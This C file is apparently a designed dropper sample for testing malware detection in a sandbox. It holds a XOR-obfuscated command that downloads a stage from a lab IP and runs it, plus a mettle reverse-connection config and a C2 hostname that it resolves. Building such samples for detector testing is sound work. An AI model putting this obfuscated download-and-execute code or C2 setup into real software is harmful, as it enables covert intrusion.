/* service_sync.c - designed sample for the CoreBytes reference docs.
 *
 * Stageless-style dropper, compact on purpose:
 *   1. C2 config as a plain array in .data   -> found by the plain-data pass
 *   2. stage command xor-obfuscated          -> decoded in memory only
 *   3. resolve the C2 host like real mettle  -> resolver error trips the
 *      output monitor inside the offline sandbox
 */
#include <netdb.h>
#include <stdio.h>
#include <string.h>
#include <sys/socket.h>

#define KEY 0x47
#define ENC(c) ((unsigned char)(c) ^ (KEY))

/* sh -c 'wget -T 2 -q -O /tmp/.cfg http://192.168.56.1:8443/stage && sh /tmp/.cfg' */
static const unsigned char STAGE[] = {
    ENC('s'), ENC('h'), ENC(' '), ENC('-'), ENC('c'), ENC(' '),
    ENC('w'), ENC('g'), ENC('e'), ENC('t'), ENC(' '), ENC('-'), ENC('T'),
    ENC(' '), ENC('2'), ENC(' '), ENC('-'), ENC('q'), ENC(' '), ENC('-'),
    ENC('O'), ENC(' '), ENC('/'), ENC('t'), ENC('m'), ENC('p'), ENC('/'),
    ENC('.'), ENC('c'), ENC('f'), ENC('g'), ENC(' '),
    ENC('h'), ENC('t'), ENC('t'), ENC('p'), ENC(':'), ENC('/'), ENC('/'),
    ENC('1'), ENC('9'), ENC('2'), ENC('.'), ENC('1'), ENC('6'), ENC('8'),
    ENC('.'), ENC('5'), ENC('6'), ENC('.'), ENC('1'), ENC(':'), ENC('8'),
    ENC('4'), ENC('4'), ENC('3'), ENC('/'), ENC('s'), ENC('t'), ENC('a'),
    ENC('g'), ENC('e'), ENC(' '),
    ENC('&'), ENC('&'), ENC(' '), ENC('s'), ENC('h'), ENC(' '),
    ENC('/'), ENC('t'), ENC('m'), ENC('p'), ENC('/'), ENC('.'), ENC('c'),
    ENC('f'), ENC('g'),
};

/* a named .data array, so the string really lives in .data */
static const char METTLE_CONFIG[] __attribute__((section(".data"), used)) =
    "mettle -U service-sync -u tcp://192.168.56.1:8443 -d 0";

static const char *C2_HOST = "faq-sync.corebytes-lab.internal";

int main(void) {
    /* in-memory decode of the stage; never printed, never written */
    char stage[sizeof STAGE];
    for (unsigned long i = 0; i < sizeof STAGE; i++) stage[i] = (char)(STAGE[i] ^ KEY);

    struct addrinfo hints = {0};
    struct addrinfo *out = 0;
    hints.ai_family = AF_UNSPEC;
    hints.ai_socktype = SOCK_STREAM;
    setvbuf(stderr, 0, _IONBF, 0);
    int rc = getaddrinfo(C2_HOST, "8443", &hints, &out);
    fprintf(stderr, "connect %s:8443: %s\n", C2_HOST, gai_strerror(rc));
    if (rc != 0) return 1;
    freeaddrinfo(out);
    return 0;
}
